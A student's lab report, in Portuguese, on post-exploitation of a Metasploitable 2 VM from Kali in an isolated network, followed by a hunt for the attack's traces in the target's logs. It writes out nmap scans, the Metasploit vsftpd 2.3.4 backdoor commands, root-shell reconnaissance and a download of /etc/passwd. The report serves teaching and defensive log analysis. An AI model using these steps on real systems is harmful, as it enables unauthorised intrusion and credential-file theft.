# Relatório de Estudo — Exercício 4: Pós-Exploração e Rastros (Kali + Metasploitable 2)

**Autor:** Pedro Nunes — estudante de cibersegurança (3º semestre), Bacabal-MA
**Data:** 14/12/2026
**Ambiente:** laboratório isolado próprio no VirtualBox, rede interna sem acesso à internet. Atacante: Kali Linux em 10.10.10.101. Alvo: Metasploitable 2 em 10.10.10.100. Nenhum sistema real foi atacado; exploração fora de laboratório só com autorização por escrito e escopo fechado.

## Objetivo

Depois de fechar os Exercícios 1 a 3 (reconhecimento, root via backdoor do vsftpd 2.3.4 e root via Samba 3.0.20), o Exercício 4 responde à pergunta seguinte: **o que se faz depois que a sessão abre, e o que o defensor enxerga disso?** Cinco blocos: quem sou eu e onde estou; reconhecimento interno; prova de acesso; gestão de sessões; e a caça aos próprios rastros nos logs do alvo (a parte Purple Team).

## A entrada, refeita com método

```bash
nmap -sn 10.10.10.0/24
```
Descoberta de hosts: 3 vivos (.1, .100 e .101).

```bash
nmap -sS -sC -sV 10.10.10.100
```
Enumeração completa em 24,79s: vsftpd 2.3.4 com login anônimo, Samba 3.0.20 com `message_signing: disabled (dangerous, but default)`, MySQL 5.0.51a, Tomcat 5.5, e o restante das 23 portas já mapeadas no Exercício 1.

No Metasploit, o fluxo já dominado:

```
search vsftpd 2.3.4
use exploit/unix/ftp/vsftpd_234_backdoor
show options
set LHOST 10.10.10.101
set RHOSTS 10.10.10.100
exploit
```

Resultado: "Backdoor has been spawned!", sessão Meterpreter aberta. Desta vez RHOSTS (alvo, .100) e LHOST (atacante, .101) foram configurados sem a troca que tinha acontecido no Exercício 2.

## Bloco 2 — Reconhecimento interno

Dentro da sessão:

```
shell
whoami        # root
id            # uid=0(root) gid=0(root)
uname -a      # Linux metasploitable 2.6.24-16-server (2008) i686
cat /etc/passwd
ip a
ss -tuln
```

Achados:
- `cat /etc/passwd` mostra os usuários da máquina: além das contas de serviço, existem `msfadmin`, `service` e `user` — contas humanas que um atacante testaria em seguida, e que um defensor precisa conhecer e revisar.
- `ss -tuln` por dentro lista as portas escutando, incluindo a **6200**, a porta da backdoor disparada pelo exploit. Por dentro, a máquina conta mais do que o scan de fora mostra.

## Bloco 3 — Prova de acesso

Erro cometido: dentro da `shell`, o comando `download /etc/passwd` retornou `/bin/sh: download: command not found`. **`download` é comando do Meterpreter, não da shell do Linux** — cada contexto tem seu conjunto de comandos, como no erro de contexto do lab do Hydra.

Correção: `exit` fecha só a shell e devolve ao prompt `meterpreter >`, sem perder a sessão. Aí:

```
download /etc/passwd
```

Resultado: 1,54 KiB baixados para `/home/kali/passwd` — prova controlada de acesso, do jeito que um relatório de pentest documenta impacto sem causar dano.

## Bloco 4 — Gestão de sessões

```
background
sessions
sessions -i 1
```

Sair da sessão sem matá-la, listar as sessões ativas (sessão 1, Meterpreter x86/linux, root em metasploitable.localdomain) e voltar para ela. Gestão básica de quem trabalha com várias máquinas ao mesmo tempo.

## Bloco 5 — Caçar os próprios rastros (Purple Team)

Invertendo o papel: login no console do alvo como administrador legítimo (`msfadmin`) e procura do que a invasão deixou nos logs.

### `auth.log` — o log que não viu nada

```bash
sudo grep -i "vsftpd\|ftp" /var/log/auth.log | tail -20
```

Única coisa que voltou: os registros do **próprio sudo** de quem estava investigando. A invasão pela backdoor não aparece, porque ela não passa pelo login normal — abre a shell direto pela porta 6200. **Nem todo ataque aparece no log mais óbvio.**

### `/var/log/vsftpd.log` — o log que viu tudo

```bash
sudo cat /var/log/vsftpd.log
```

Registrado com data e hora, desde o dia 12/12:
- `CONNECT: Client "10.10.10.101"` — cada conexão do Kali no FTP.
- `OK LOGIN: Client "10.10.10.101", anon password "IEUser@"` — o script `ftp-anon` do Nmap logando como anônimo. A senha "IEUser@" é a assinatura clássica do Nmap: o log entrega até qual ferramenta foi usada.

### `syslog` — o scan também deixou desenho

```bash
sudo grep -i "6200\|connect" /var/log/syslog | tail -20
```

Conexões do 10.10.10.101 em sequência rápida no Postfix (SMTP) e no Telnet, com "lost connection after STARTTLS" repetido — o padrão clássico de varredura de portas, visível para quem sabe ler.

### `last` e `who` — a sessão também registrou

O `root pts/0` aparece como logado desde as 16:37 do dia 14/12: a shell obtida pela backdoor também deixou registro de sessão.

## Leitura defensiva (o que fica)

- **Um log só é um olho fechado.** O `auth.log` não viu a invasão; o log do serviço FTP viu conexão, horário, IP de origem e a ferramenta. Defesa de verdade cruza os logs dos serviços, não só o de autenticação.
- **Assinaturas entregam a ferramenta.** "IEUser@" no login anônimo denuncia o Nmap. Quem defende pode alertar sobre padrões conhecidos, não só sobre falhas de login.
- **Varredura tem desenho.** Muitas conexões curtas do mesmo IP, em serviços diferentes, em segundos: é assim que um scan aparece no syslog, e é um alerta simples de construir.
- **Contas esquecidas são porta.** `service` e `user` no `/etc/passwd` são o tipo de conta que ninguém lembra de revisar — e que o atacante testa primeiro.
- **Prova sem dano.** Baixar um arquivo como evidência, em vez de alterar o sistema, é a prática profissional de pentest: documentar impacto sem causar prejuízo.

## Método que fica

Entrar é metade do trabalho. A outra metade é entender o que a máquina revela por dentro e o que a sua passagem deixou registrado — porque é exatamente isso que o defensor do outro lado vai ler. Exercício 4 fecha o ciclo Red → Purple: atacar, depois sentar na cadeira de quem defende e caçar os próprios rastros.
